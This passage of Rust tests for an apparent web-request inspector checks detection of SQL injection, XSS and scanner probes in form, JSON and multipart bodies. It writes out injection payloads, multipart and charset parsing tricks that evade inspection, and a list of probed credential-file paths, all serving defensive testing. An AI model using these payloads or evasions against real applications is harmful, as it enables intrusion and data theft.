    /// what reads by it. A body of another type is read as what it is.
    #[test]
    fn a_body_of_another_type_is_read_as_what_it_is() {
        let seen = |body: &str| {
            let found = Reading::other().inspect(body.as_bytes());
            (found.sql, found.xss, found.unread)
        };
        let field = |name: &str| Some(name.to_string());
        assert_eq!(seen(r#"{"q": "' or 1=1--"}"#), (field("q"), None, false));
        assert_eq!(
            seen("\n  [{\"text\": \"<script>alert(1)</script>\"}]"),
            (None, field("text"), false)
        );
        assert_eq!(
            seen("user=ada&password=%27+or+1%3D1--"),
            (field("password"), None, false)
        );
        assert_eq!(
            seen("q=%3Cscript%3Ealert(1)%3C%2Fscript%3E\r\n"),
            (None, field("q"), false)
        );
        // A form is one without a blank, whatever else is in it.
        assert_eq!(seen("q=caf\u{e9}%27+or+1%3D1--"), (field("q"), None, false));
        assert_eq!(
            seen("<script>alert(1)</script>=1"),
            (None, field("(name)"), false)
        );
        // What was read of JSON before it went wrong is looked at.
        assert_eq!(seen("{\"q\": \"' or 1=1--\",}"), (field("q"), None, false));
        assert_eq!(
            seen("{\"q\": \"<script>alert(1)</script>\", // note\n}"),
            (None, field("q"), false)
        );
        // No further than it is JSON: what begins as JSON does and is
        // none may be a template, or one record to a line, and is text
        // from there on. An application that reads on all the same (a
        // name without quotes, strings in single quotes) is not
        // covered under another type; under its own such a body is said
        // not to have been read (`large_body`).
        for body in [
            "{q: \"1 union select 1,2,3--\"}",
            "{'q': \"' or 1=1--\"}",
            "{% extends \"base.html\" %}\n<script src=\"/app.js\"></script>",
            "{{ title }} <script>alert(1)</script> ' or 1=1--",
            "[draft] ' or 1=1-- <script>alert(1)</script>",
            "{\"index\": {}}\n{\"msg\": \"<script src=x></script> ' or 1=1--\"}\n",
        ] {
            assert_eq!(seen(body), (None, None, false), "{body}");
        }
        // What goes wrong inside an object is another matter: a number
        // too large for this, or lists deeper than this goes, are read by
        // JavaScript and Python, which read on to what is behind. The
        // body is looked at as it is then.
        let body = field("(body)");
        assert_eq!(
            seen(r#"{"n":1e999,"q":"' or 1=1--"}"#),
            (body.clone(), None, false)
        );
        let deep = format!(
            r#"{{"a":{}1{},"q":"' or 1=1--"}}"#,
            "[".repeat(200),
            "]".repeat(200)
        );
        assert_eq!(seen(&deep), (body.clone(), None, false));
        // Also before any name of an object is read.
        let lists = format!(r#"{}1{},"' or 1=1--"]"#, "[".repeat(200), "]".repeat(199));
        for attack in [
            r#"[1e999,{"q":"' or 1=1--"}]"#,
            r#"{"\udc00":0,"q":"' or 1=1--"}"#,
            r#"{"a":NaN,"q":"' or 1=1--"}"#,
            r#"[Infinity,"' or 1=1--"]"#,
            "{\"a\": 1,\n \"b\": -Infinity,\n \"q\": \"' or 1=1--\"}",
            r#"[1,2,  NaN, "' or 1=1--"]"#,
            r#"{"q":"\ud800","r":"' or 1=1--"}"#,
            &lists,
        ] {
            assert_eq!(seen(attack), (body.clone(), None, false), "{attack}");
        }
        // What goes wrong as written, after a name or not, is text: JSON
        // that only a lenient application reads is not read here.
        for text in [
            "{\"a\": 1, // <script>alert(1)</script> ' or 1=1--\n}",
            "{\"a\": 1, 'b': \"' or 1=1--\"}",
            "{\"a\": Nope, \"q\": \"' or 1=1--\"}",
            "{\"a\": NaNa, \"q\": \"' or 1=1--\"}",
            "[NaNoWriMo 2024] <script>alert(1)</script> ' or 1=1--",
            "[Infinity War] review: <script>alert(1)</script>",
            "[Info] <script>alert(1)</script> ' or 1=1--",
            "{\"a\": \"x\", \"msg\": \"<script src=a></script> ' or 1=1--",
            "[2024-12-01 10:00:00] GET /x <script src=a></script> ' or 1=1--",
            "{\"a\": 1} or so <script>alert(1)</script> ' or 1=1--",
            "[true story] <script>alert(1)</script>",
        ] {
            assert_eq!(seen(text), (None, None, false), "{text}");
        }
        // A mark of the byte order before it is read past, as Python does.
        assert_eq!(
            seen("\u{feff}{\"q\": \"' or 1=1--\"}"),
            (field("q"), None, false)
        );
        // Text, XML and what is packed are not read: they are what people
        // write, and say anything.
        for body in [
            "' or 1=1-- <script>alert(1)</script>",
            "it's 1 = 1 or so; select what you like <script>",
            "<?xml version=\"1.0\"?><q a=\"' or 1=1--\">1 union select 1,2</q>",
            "q=' or 1=1--",
            "q=%27+or+1%3D1--\u{0}",
            "q=%27+or+1%3D1--\u{7f}",
            "q=%27+or\t1%3D1--",
            "%27+or+1--",
            "\u{1f}\u{8b}\u{8}q=%27+or+1%3D1--",
            "",
            "   ",
        ] {
            assert_eq!(seen(body), (None, None, false), "{body}");
        }
        // And what is honest in a form or in JSON is so under any name,
        // also as Python's `json.dumps` writes it, with `NaN` in it.
        for body in [
            r#"{"loss": NaN, "note": "it's 1 or 2 <b>tops</b>", "best": Infinity}"#,
            r#"[{"id": 1, "score": -Infinity, "name": "O'Reilly"}, {"id": 2}]"#,
            r#"{"q": "select a seat from the map", "n": [1, 2]}"#,
            "[draft] notes for tuesday",
            "{{ template }} or {% block %}",
            "a=b&c=d",
            "dGhpcyBpcyBiYXNlNjQ=",
            "eyJhbGciOiJIUzI1NiJ9.e30.abc_-==",
            "x=1",
        ] {
            assert_eq!(seen(body), (None, None, false), "{body}");
        }
    }

    #[test]
    fn a_form_in_parts_with_no_part_is_read_as_it_is() {
        let none = inspect_body(
            &Body::Multipart("a\\@b".into()),
            b"--a@b\r\n\r\n<script>alert(1)</script>\r\n--a@b--\r\n",
        );
        assert_eq!(none.xss.as_deref(), Some("(body)"));
        assert!(none.unread);
    }

    /// JSON under a type that says a form, or in a field of a form, is
    /// read as JSON too: an application that reads JSON whatever the type
    /// says takes `\u0027` for a quote (the review of 2026-12-15).
    #[test]
    fn json_in_a_form_is_read_as_json() {
        let field = |name: &str| Some(name.to_string());
        let attack =
            r#"{"q":"1\u0027 or 1\u003d1-- ","h":"\u003cscript\u003ealert(1)\u003c/script\u003e"}"#;
        let form = "application/x-www-form-urlencoded";
        let parts = "multipart/form-data; boundary=XyZ";
        for kind in [
            form,
            parts,
            "application/x-www-form-urlencoded; charset=utf-8",
        ] {
            let found = Reading::of([kind]).unwrap().inspect(attack.as_bytes());
            assert_eq!((found.sql, found.xss), (field("q"), field("h")), "{kind}");
        }
        // With an `&` and a `=` in a string, which a form is cut at.
        let cut = r#"{"a":"x&y=z","q":"1\u0027 or 1\u003d1-- "}"#;
        let found = Reading::of([form]).unwrap().inspect(cut.as_bytes());
        assert_eq!(found.sql, field("q"));
        // In a field of a form, as it is sent; and in a part.
        let coded = "operations=%7B%22q%22%3A%221%5Cu0027+or+1%5Cu003d1--+%22%7D&x=1";
        let found = Reading::of([form]).unwrap().inspect(coded.as_bytes());
        assert_eq!(found.sql, field("q"));
        // With no escape in it, as GraphQL's uploads send one.
        let variables = "variables=%7B%22id%22%3A%221+or+1%3D1%22%7D";
        let found = Reading::of([form]).unwrap().inspect(variables.as_bytes());
        assert_eq!(found.sql, field("id"));
        let part = format!(
            "--XyZ\r\nContent-Disposition: form-data; name=\"operations\"\r\n\r\n{attack}\r\n--XyZ--"
        );
        let found = Reading::of([parts]).unwrap().inspect(part.as_bytes());
        assert_eq!((found.sql, found.xss), (field("q"), field("h")));
        // What begins as JSON and is none: its escapes written out.
        let broken = "note=%7B1%5Cu0027+or+1%5Cu003d1--+";
        let found = Reading::of([form]).unwrap().inspect(broken.as_bytes());
        assert_eq!(found.sql, field("note"));
        // Honest JSON under a form's type finds nothing, and is not said
        // to be read otherwise for it.
        let honest = r#"{"name":"O\u0027Brien","note":"3 \u003c 4","tags":["a&b","c=d"]}"#;
        let found = Reading::of([form]).unwrap().inspect(honest.as_bytes());
        assert_eq!((found.sql, found.xss, found.unread), (None, None, false));
    }

    #[test]
    fn injections_are_found_in_bodies() {
        let seen = |kind: &Body, body: &str| {
            let found = inspect_body(kind, body.as_bytes());
            (found.sql, found.xss)
        };
        let field = |name: &str| Some(name.to_string());

        // A form, which is written like a query.
        let form = Body::Form;
        // Two values that end at a zero byte, one after the other: what
        // the first was cut to is no part of the second.
        assert_eq!(seen(&form, "a=x%27+or%00&b=+1%00"), (None, None));
        assert_eq!(
            seen(&form, "a=x%27+or%00&b=x%27+or+1%00"),
            (field("b"), None)
        );
        assert_eq!(
            seen(&form, "user=ada&password=%27+or+1%3D1--"),
            (field("password"), None)
        );
        assert_eq!(
            seen(&form, "user=ada&password=1%2523+or+1%3D1"),
            (field("password"), None)
        );
        assert_eq!(
            seen(
                &form,
                "comment=%3Cscript%3Ealert(1)%3C%2Fscript%3E&id=1+union+select+1,2"
            ),
            (field("id"), field("comment"))
        );
        assert_eq!(seen(&form, "%27+or+1%3D1--=x"), (field("(name)"), None));
        assert_eq!(
            seen(
                &form,
                "user=O%27Reilly&note=select+a+seat+from+the+map&empty=&flag"
            ),
            (None, None)
        );

        // JSON, where values are text as they are, at any depth.
        let json = Body::Json;
        assert_eq!(
            seen(
                &json,
                r#"{"user": "ada", "filter": {"name": "' or 1=1--"}}"#
            ),
            (field("name"), None)
        );
        assert_eq!(
            seen(
                &json,
                r#"{"tags": ["a", "<script>alert(1)</script>"], "n": 1}"#
            ),
            (None, field("tags"))
        );
        assert_eq!(
            seen(&json, r#"["1 union select 1,2"]"#),
            (field("(body)"), None)
        );
        assert_eq!(
            seen(&json, r#"{"' or 1=1--": true}"#),
            (field("(name)"), None)
        );
        // In JSON a plus is a plus, and a percent sign is one too.
        assert_eq!(
            seen(
                &json,
                r#"{"q": "1+1=2", "sale": "50% off", "who": "O'Reilly", "n": null}"#
            ),
            (None, None)
        );
        // What is not JSON after all is read as one piece of text.
        assert_eq!(
            seen(&json, r#"{"q": "x' or 1=1--"#),
            (field("(body)"), None)
        );
        assert_eq!(seen(&json, "not json at all"), (None, None));

        // A form in parts: fields are read, files are not, their names are.
        let parts = Body::Multipart("XyZ".into());
        let body = "preamble\r\n--XyZ\r\nContent-Disposition: form-data; name=\"title\"\r\n\r\nhello\r\n\
                    --XyZ\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n' or 1=1--\r\n\
                    --XyZ\r\nContent-Disposition: form-data; name=\"file\"; filename=\"a.sql\"\r\n\
                    Content-Type: text/plain\r\n\r\n1 union select 1,2 <script>alert(1)</script>\r\n\
                    --XyZ--\r\n";
        assert_eq!(seen(&parts, body), (field("q"), None));
        let named = "--XyZ\r\nContent-Disposition: form-data; name=\"f\"; filename=\"<svg onload=alert(1)>.png\"\r\n\r\nPNG\r\n--XyZ--";
        assert_eq!(seen(&parts, named), (None, field("(filename)")));
        // And a field's name, as the names of a form's fields are, a file's
        // too.
        for name in ["x' or 1=1--", "<svg onload=alert(1)>"] {
            for file in ["", "; filename=\"a.png\""] {
                let part = format!(
                    "--XyZ\r\nContent-Disposition: form-data; name=\"{name}\"{file}\r\n\r\nPNG\r\n--XyZ--"
                );
                let found = seen(&parts, &part);
                assert!(
                    found.0 == field("(name)") || found.1 == field("(name)"),
                    "{part}"
                );
            }
        }
        // An honest file name has an apostrophe often enough.
        let cv = "--XyZ\r\nContent-Disposition: form-data; name=\"cv\"; filename=\"O'Brien's CV.pdf\"\r\n\r\nPDF\r\n--XyZ--";
        assert_eq!(seen(&parts, cv), (None, None));
        assert_eq!(seen(&parts, "no parts in here"), (None, None));
        assert_eq!(seen(&parts, "--XyZ\r\nbroken"), (None, None));
    }

    // The ways around the reading of bodies that the review of 2026-11-22
    // found (C3). Each was passed on unread and without a finding.
    #[test]
    fn bodies_are_read_as_the_application_reads_them() {
        let seen = |kind: &Body, body: &str| {
            let found = inspect_body(kind, body.as_bytes());
            (found.sql, found.xss, found.unread)
        };
        let field = |name: &str| Some(name.to_string());
        let parts = Body::Multipart("XyZ".into());

        // A file is told by `Content-Disposition`, not by another line.
        let other_line = "--XyZ\r\nContent-Disposition: form-data; name=\"q\"\r\n\
                          Content-Type: text/plain; filename=x\r\n\r\n' or 1=1--\r\n--XyZ--";
        assert_eq!(seen(&parts, other_line), (field("q"), None, false));
        // A last part without its closing `--XyZ--`, and a head that ends
        // in bare `\n`.
        let unclosed = "--XyZ\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n' or 1=1--";
        assert_eq!(seen(&parts, unclosed), (field("q"), None, false));
        let bare = "--XyZ\nContent-Disposition: form-data; name=\"q\"\n\n' or 1=1--\n--XyZ--";
        assert_eq!(seen(&parts, bare), (field("q"), None, false));

        // A file is one only where every application takes it for one:
        // not with a `;` in quotes before the name, a folded line, two
        // dispositions, or a blank before `=`.
        for head in [
            "Content-Disposition: form-data; x=\"; filename=y\"; name=\"q\"",
            "X-A: b\r\n Content-Disposition: form-data; name=\"f\"; filename=\"f\"\r\n\
             Content-Disposition: form-data; name=\"q\"",
            "Content-Disposition: form-data; name=\"q\"; filename=\"f\"\r\n\
             Content-Disposition: form-data; name=\"q\"",
            "Content-Disposition: form-data; name=\"q\"; filename =\"f\"",
            "Content-Disposition: form-data; name=\"q\"; filename*=UTF-8''f",
            // An empty file name (Go), `'` as a quote and `\` before one
            // (PHP), a bare `\r` as a line break (Werkzeug).
            "Content-Disposition: form-data; name=\"q\"; filename=\"\"",
            "Content-Disposition: form-data; x='; filename=y'; name=\"q\"",
            "Content-Disposition: form-data; name=\"q\"; x=\"a\\\"; filename=y\"",
            "X-A: b\rContent-Disposition: form-data; name=\"q\"\r\n\
             Content-Disposition: form-data; name=\"q\"; filename=\"f\"",
            // No type first, which Python's parsers take `filename` for;
            // a file name Werkzeug does not read.
            "Content-Disposition: filename=\"f\"; name=\"q\"",
            "Content-Disposition: form-data; name=\"q\"; filename= \"f\"",
            "Content-Disposition: form-data; name=\"q\"; filename=(f)",
            "Content-Disposition: form-data; name=\"q\"; filename=/etc/x",
            // The file's name on a line that goes on, with a blank or a
            // tab, which Django reads as a line that says nothing.
            "Content-Disposition: form-data; name=\"q\"\r\n ; filename=\"f\"",
            "Content-Disposition: form-data; name=\"q\"\r\n\t; filename=\"f\"",
            // A blank line of a bare `\n`, where the head goes on for one
            // that ends it at `\r\n\r\n` alone, and names a field.
            "Content-Disposition: form-data; name=\"q\"; filename=\"f\"\r\n\n\
             Content-Disposition: form-data; name=\"q\"",
        ] {
            let body = format!("--XyZ\r\n{head}\r\n\r\n' or 1=1--\r\n--XyZ--");
            assert!(seen(&parts, &body).0.is_some(), "{head}");
        }
        let file = "--XyZ\r\nContent-Disposition: form-data; name=\"q\"; filename=\"f\"\r\n\r\n\
                    ' or 1=1--\r\n--XyZ--";
        assert_eq!(seen(&parts, file), (None, None, false));
        // A delimiter after a bare `\n` or with more on its line is one to
        // some applications and not to others; one after a bare `\r` is
        // inside a file's content. Neither part is taken for a file.
        let sure_file = "Content-Disposition: form-data; name=\"f\"; filename=\"f\"\r\n\r\n";
        let field = |name: &str| Some(name.to_string());
        for (before, after) in [("x\n--XyZ\r\n", ""), ("x\r\n--XyZabc\r\n", "")] {
            let body = format!(
                "--XyZ\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n{before}{sure_file}\
                 ' or 1=1--{after}\r\n--XyZ--"
            );
            assert!(seen(&parts, &body).0.is_some(), "{before:?}");
        }
        let inner = format!(
            "--XyZ\r\n{sure_file}PNG\r--XyZ\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n\
             ' or 1=1--\r\n--XyZ--"
        );
        assert!(seen(&parts, &inner).0.is_some());
        // A file that holds a form with a boundary of its own, such as Go
        // puts together from `boundary*0=Q; boundary*1=R`, is read, and may
        // be read otherwise.
        let wrapped = format!(
            "--XyZ\r\n{sure_file}--QR\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n\
             ' or 1=1--\r\n--QR--\r\n--XyZ--"
        );
        let (sql, _, unread) = seen(&parts, &wrapped);
        assert!(sql.is_some() && unread);
        // So is what is before the first delimiter or after the closing
        // one, if it holds a form.
        let hidden =
            "--Q\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n' or 1=1--\r\n--Q--\r\n";
        for body in [
            format!(
                "{hidden}--XyZ\r\nContent-Disposition: form-data; name=\"a\"\r\n\r\nb\r\n--XyZ--"
            ),
            format!(
                "--XyZ\r\nContent-Disposition: form-data; name=\"a\"\r\n\r\nb\r\n--XyZ--\r\n{hidden}"
            ),
        ] {
            let (sql, _, unread) = seen(&parts, &body);
            assert!(sql.is_some() && unread, "{body}");
        }
        let preamble = "This is a multi-part message in MIME format.\r\n--XyZ\r\n\
                        Content-Disposition: form-data; name=\"a\"\r\n\r\nb\r\n--XyZ--\r\n";
        assert_eq!(seen(&parts, preamble), (None, None, false));
        // A file that only mentions the header is still a file.
        let code = format!(
            "--XyZ\r\n{sure_file}res.setHeader('Content-Disposition', 'attachment');\r\n\
             x = 1 or 1=1;\r\n--XyZ--"
        );
        assert_eq!(seen(&parts, &code), (None, None, false));
        assert!(holds_form(b"--Q\nX-A: b\rcontent-DISPOSITION: x"));
        assert!(!holds_form(b"--Q\r\n\r\nContent-Disposition: x"));
        // A delimiter inside a value is part of the value.
        let inside = "--XyZ\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\nx--XyZ' or 1=1--\r\n--XyZ--";
        assert_eq!(seen(&parts, inside), (field("q"), None, false));
        // A part in an encoding of its own, and a form with no part, may
        // be read otherwise.
        let printable = "--XyZ\r\nContent-Disposition: form-data; name=\"q\"\r\n\
                         Content-Transfer-Encoding: quoted-printable\r\n\r\n=27 or 1=3D1--\r\n--XyZ--";
        assert_eq!(seen(&parts, printable), (None, None, true));
        assert_eq!(seen(&parts, "q=1"), (None, None, true));

        // JSON that serde_json gives up on and an application reads on:
        // what comes after is read with its escapes undone, and the body
        // may be read otherwise.
        let json = Body::Json;
        let huge = r#"{"a":1e999,"q":"\u0027 or 1=1--"}"#;
        assert_eq!(seen(&json, huge), (field("(body)"), None, true));
        let lone = r#"{"a":"\ud800","q":"\u003cscript\u003ealert(1)\u003c/script\u003e"}"#;
        assert_eq!(seen(&json, lone).1, field("(body)"));
        let deep = "[".repeat(129) + r#"{"q":"\u0027 or 1=1--"}"#;
        assert_eq!(seen(&json, &deep).0, field("(body)"));
        assert!(seen(&json, r#"{"z":"'","a":1e999,"q":"' or 1=1--"}"#).2);
        let wide: Vec<u8> = r#"{"q":"' or 1=1--"}"#.bytes().flat_map(|b| [b, 0]).collect();
        assert!(inspect_body(&json, &wide).unread);
        assert_eq!(
            &*unescaped(br#"a\u0027\"\\\n\ud83d\ude00\ud800x\q\u+027"#),
            "a'\"\\\n😀\u{FFFD}x\\q\\u+027".as_bytes()
        );

        // A body's values are read to their end.
        let padded = format!("q={}+union+select+password+from+users", "1,".repeat(2100));
        assert_eq!(seen(&Body::Form, &padded), (field("q"), None, false));
        let long_and_honest = format!("q={}", "the selected few, ".repeat(2000));
        assert_eq!(seen(&Body::Form, &long_and_honest), (None, None, false));

        // The type ends where PHP ends it. A character set in which ASCII
        // is not written as ASCII, two types, or two boundaries are read
        // every way, and said to be doubtful.
        let of = |types: &[&str]| Reading::of(types).map(|r| (r.kinds, r.doubtful));
        let multipart = |boundary: &str| Body::Multipart(boundary.into());
        let form = "application/x-www-form-urlencoded";
        assert_eq!(
            of(&["application/x-www-form-urlencoded,x"]),
            Some((vec![Body::Form], false))
        );
        assert_eq!(of(&["application/json x"]), Some((vec![Body::Json], false)));
        // What Laravel takes for JSON is read as JSON too; beside another
        // reading only is that doubtful.
        for kind in [
            "application/vnd.api +json",
            "text/plain; x=/json",
            "text/json",
            "text/json; charset=utf-8",
        ] {
            assert_eq!(of(&[kind]), Some((vec![Body::Json], false)), "{kind}");
        }
        // `jsonx` too, as Laravel takes it: JSON Lines are read as JSON,
        // and are no finding where they do not parse.
        for kind in [
            "application/jsonl",
            "application/json-seq",
            "application/jsonx",
        ] {
            assert_eq!(of(&[kind]), Some((vec![Body::Json], false)), "{kind}");
            let reading = Reading::of([kind]).unwrap();
            let lines = reading.inspect(b"{\"a\": 1}\n{\"b\": \"' or 1=1--\"}\n");
            assert!(!lines.unread && lines.sql.is_some(), "{kind}");
        }
        assert!(
            Reading::of(["application/json"])
                .unwrap()
                .inspect(b"{\"a\": 1}\n{}")
                .unread
        );
        assert!(
            !Reading::of(["text/json"])
                .unwrap()
                .inspect(b"{\"a\": 1}\n{}")
                .unread
        );
        assert_eq!(of(&["application/ json"]), None);
        assert_eq!(
            of(&["multipart/form-data; boundary=x/json"]),
            Some((vec![multipart("x/json"), Body::Json], true))
        );
        for set in [
            "utf-16",
            "\"UTF-32BE\"",
            "utf-7",
            "cp037",
            "utf_16",
            "u16",
            "csibm037",
            "cp1047",
            "utf_7",
            "ISO-2022-JP",
            "hz-gb-2312",
        ] {
            let kind = format!("application/json; charset={set}");
            assert_eq!(of(&[&kind]), Some((vec![Body::Json], true)), "{set}");
        }
        for set in [
            "UTF-8",
            "ISO-8859-1",
            "ISO_8859-1",
            "latin-1",
            "GBK",
            "Shift_JIS",
            "",
            "windows-1252",
            "EUC-JP",
            "koi8-r",
            "Big5",
            "us-ascii",
            "csISOLatin1",
            "windows-874",
            "cp949",
            "x-euc-jp",
            "ANSI_X3.4-1968",
            "unicode-1-1-utf-8",
            "\"utf-8\"",
        ] {
            let kind = format!("{form}; charset={set}");
            assert_eq!(of(&[&kind]), Some((vec![Body::Form], false)), "{set}");
        }
        let twice = format!("{form}; charset=utf-8; charset=utf-16");
        assert_eq!(of(&[&twice]), Some((vec![Body::Form], true)));
        assert_eq!(of(&["text/plain", form]), Some((vec![Body::Form], true)));
        assert_eq!(
            of(&["application/json", form]),
            Some((vec![Body::Json, Body::Form], true))
        );
        assert_eq!(
            of(&["multipart/form-data; boundary=\"XyZ\""]),
            Some((vec![multipart("XyZ")], false))
        );
        // PHP's boundary follows the first `boundary` anywhere in the type.
        for (kind, php) in [
            ("multipart/form-data; xboundary=a; boundary=b", "a"),
            ("multipart/form-data,boundary=a; boundary=b", "a"),
            ("multipart/form-data; x=boundary=a; boundary=b", "a"),
        ] {
            assert_eq!(
                of(&[kind]),
                Some((vec![multipart("b"), multipart(php)], true)),
                "{kind}"
            );
        }
        assert_eq!(
            of(&["multipart/form-data; boundary=\"a\"b"]),
            Some((vec![multipart("\"a\"b"), multipart("a")], true))
        );
        assert_eq!(
            of(&["multipart/form-data; boundary=a; boundary=b"]),
            Some((vec![multipart("a"), multipart("b")], true))
        );
        // A backslash in quotes takes the next character as it is: to Go
        // before one of the specials, to python-multipart before a quote
        // or a backslash, by the RFC before any. To others it is a
        // backslash. Each is read.
        assert_eq!(
            of(&["multipart/form-data; boundary=\"a\\@b\""]),
            Some((vec![multipart("a\\@b"), multipart("a@b")], true))
        );
        assert_eq!(
            of(&["multipart/form-data; boundary=\"a\\x\\@c\""]),
            Some((
                vec![
                    multipart("a\\x\\@c"),
                    multipart("a\\x@c"),
                    multipart("ax@c")
                ],
                true
            ))
        );
        assert_eq!(
            of(&["multipart/form-data; boundary=\"a\\\\b\\@c\""]),
            Some((
                vec![
                    multipart("a\\\\b\\@c"),
                    multipart("a\\b\\@c"),
                    multipart("a\\b@c")
                ],
                true
            ))
        );
        // python-multipart undoes `\\\\` and then `\\"`, one after the other.
        let kinds = |kind: &str| Reading::of([kind.to_string()]).unwrap().kinds;
        assert!(
            kinds("multipart/form-data; boundary=\"a\\\\\"b\"").contains(&multipart("a\"b")),
            "{:?}",
            kinds("multipart/form-data; boundary=\"a\\\\\"b\"")
        );
        // Of two boundaries the last is what python-multipart takes: its
        // readings are not what is left out.
        let two = "multipart/form-data; boundary=\"p\\@q\\\\r\"; boundary=\"a\\\\b\"";
        assert!(kinds(two).contains(&multipart("a\\b")), "{:?}", kinds(two));
        // Of three that are told apart, PHP reads its own as written, and
        // the readings of the first (busboy's) and of the last all fit.
        let three = "multipart/form-data; xboundary=\"a\\\\b\\@c\\xd\"; boundary=\"f\\\\1\"; \
                     boundary=\"l\\\\2\\@3\\x4\"";
        for read in [
            "a\\\\b\\@c\\xd",
            "f\\1",
            "l\\2\\@3\\x4",
            "l\\2@3\\x4",
            "l\\2@3x4",
        ] {
            assert!(
                kinds(three).contains(&multipart(read)),
                "{read}: {:?}",
                kinds(three)
            );
        }
        let chrome = "multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxk";
        assert_eq!(
            of(&[chrome]),
            Some((vec![multipart("----WebKitFormBoundary7MA4YWxk")], false))
        );
        // However many are said, a body is read a few ways at most.
        let many: String = (0..5000).map(|i| format!(";boundary={i}")).collect();
        let many = Reading::of([format!("multipart/form-data{many}")]).unwrap();
        assert!(many.kinds.len() <= MOST_BOUNDARIES && many.doubtful);
        // A form and JSON are always among them.
        let mut types: Vec<String> = (0..100)
            .map(|i| format!("multipart/form-data; boundary=a{i}; boundary=b{i}"))
            .collect();
        types.push(form.to_string());
        let read = Reading::of(&types).unwrap();
        assert!(read.kinds.len() <= MOST_BOUNDARIES + 1 && read.kinds.contains(&Body::Form));
        assert_eq!(read.inspect(b"q=%27+or+1%3D1--").sql, field("q"));
        let pieces = "multipart/form-data; boundary*1=R; boundary*0=Q";
        assert_eq!(of(&[pieces]), Some((vec![multipart("R")], true)));
        let pieces = "multipart/form-data; boundary=R; boundary*=UTF-8''QR";
        assert_eq!(of(&[pieces]), Some((vec![multipart("R")], true)));
        assert_eq!(
            of(&["multipart/form-data; boundary=a,b"]),
            Some((vec![multipart("a,b"), multipart("a")], true))
        );
        assert_eq!(of(&["multipart/form-data"]), None);
        assert_eq!(of(&["text/plain"]), None);
        // What is found in any of the ways is found.
        let both = Reading::of(["application/json", form]).unwrap();
        assert_eq!(both.inspect(b"q=%27+or+1%3D1--").sql, field("q"));
    }

    #[test]
    fn long_uris_are_found() {
        let query = "t=".to_string() + &"a".repeat(LONG_URI);
        assert_eq!(found(&format!("/cb?{query}")), ["long_uri"]);
        assert_eq!(
            found(&format!("/cb?{}", &query[..LONG_URI - 3])),
            [] as [&str; 0]
        );
    }

    #[test]
    fn scanner_targets_are_told_from_ordinary_misses() {
        for path in [
            "/wp-login.php",
            "/index.PHP",
            "/a/b/c/.env",
            "/x/y/z/.git/config",
            "/backup.sql",
            "/config.yml",
            "/index.php~",
            "/cgi-bin/luci",
            "/phpMyAdmin/",
            "/actuator/env",
            "/admin/login.asp",
            "/server.key",
            "/.claude/settings.json",
            "/.config/gcloud/credentials.db",
            "/home/.codex/auth.json",
            "/api/actuator/env",
            "/terraform.tfvars",
            "/storage/logs/laravel.log",
            "/backup/site.sql.gz",
            "/secrets.json",
            "/client_secrets.json",
            "/config/credentials.xml",
            "/service-account-key.json",
            "/appsettings.Development.json",
            "/phpinfo",
            "/symfony/_profiler/phpinfo",
            "/settings.py",
            "/config/database.rb",
            "/db.SQL.7z",
            "/.php",
            // What follows a `;` is parameters to the servers that take it
            // so, and what follows a script is handed to it.
            "/missing/a1.php;x",
            "/missing/a1.php;x=1/more",
            "/missing/a1.php/x",
            "/a.jsp;jsessionid=0/x",
            "/.env;x",
            "/shell.ASPX/a/b",
        ] {
            assert!(scanner_target(path).is_some(), "{path}");
        }
        // What is counted is the script: a wiki's page that is not there,
        // `/index.php/Missing_Page`, is the same thing asked for as the
        // next one, and so is a script under another session's name.
        for (path, target) in [
            ("/index.php/Missing_Page", "/index.php"),
            ("/index.php/Another", "/index.php"),
            ("/Wiki/Index.PHP/s/gone", "/wiki/index.php"),
            ("/a.jsp;jsessionid=0/x", "/a.jsp"),
            ("/app/list.do;jsessionid=1", "/app/list.do"),
            ("/x/.env", "/x/.env"),
            // What is asked for behind a script is counted for itself.
            ("/index.php/.env", "/index.php/.env"),
            ("/index.php/.git/config", "/index.php/.git/config"),
            (
                "/index.php/_ignition/execute-solution",
                "/index.php/_ignition/execute-solution",
            ),
            ("/index.php/backup.sql", "/index.php/backup.sql"),
            ("/index.php/wp-login.php", "/index.php/wp-login.php"),
            ("/index.php/a/b/Missing", "/index.php"),
            ("/old/index.php", "/old/index.php"),
        ] {
            assert_eq!(scanner_target(path).as_deref(), Some(target), "{path}");
        }
        for path in [
            "/",
            "/favicon.ico",
            "/missing/page",
            "/images/logo.png",
            "/api/users/alice",
            "/v2/library/app/blobs/sha256:0123abcd",
            "/maven2/org/x/y/1.0/y-1.0.pom",
            "/dists/stable/main/i18n/Translation-en.gz",
            "/robots.txt",
            "/feed.xml",
            "/config.json",
            "/vendor/app.js",
            "/.well-known/security.txt",
            "/.auth/me",
            "/.auth/login/aad/callback",
            "/.assets/scripts/app.js",
            "/dav/photos/._beach.jpg",
            "/.netlify/functions/api/items/17",
            "/.lp",
            "/.rum/old-build/rum.js",
            "/a/./b",
            "/x/y/actuator/z",
            "/downloads/mysql.tar.gz",
            "/api/secrets/42",
            "/secret-santa",
            "/account/credentials",
            "/blog/the-secret-of-go",
            "/missing/page;x=1",
            "/docs/php.net/intro",
            "/v1.2/notes;draft",
            "/logs.old/today",
        ] {
            assert!(scanner_target(path).is_none(), "{path}");
        }
    }

    #[test]
    fn findings_have_names_and_defaults() {
        for finding in Finding::ALL {
            assert_eq!(Finding::named(finding.name()), Some(finding));
        }
        assert_eq!(Finding::named("sql"), None);
        assert_eq!(Finding::PathTraversal.default_action(), Action::Refuse);
        assert_eq!(Finding::Probing.default_action(), Action::Strike);
        assert_eq!(Finding::SqlInjection.default_action(), Action::Strike);
        assert_eq!(Finding::Xss.default_action(), Action::Strike);
        assert_eq!(Finding::LongUri.default_action(), Action::Log);
        assert_eq!(Finding::FileInclusion.default_action(), Action::Strike);
        assert_eq!(Finding::CommandInjection.default_action(), Action::Strike);
        assert_eq!(Finding::Exploit.default_action(), Action::Refuse);
        assert!(Action::Refuse > Action::Strike && Action::Strike > Action::Log);
        assert_eq!(Action::named("strike"), Some(Action::Strike));
        assert_eq!(Action::named("block"), None);
        assert_eq!(fingerprint("/a"), fingerprint("/a"));
        assert_ne!(fingerprint("/a"), fingerprint("/b"));
    }
}

/// The reader of bodies gives what the one before it gave, which built a
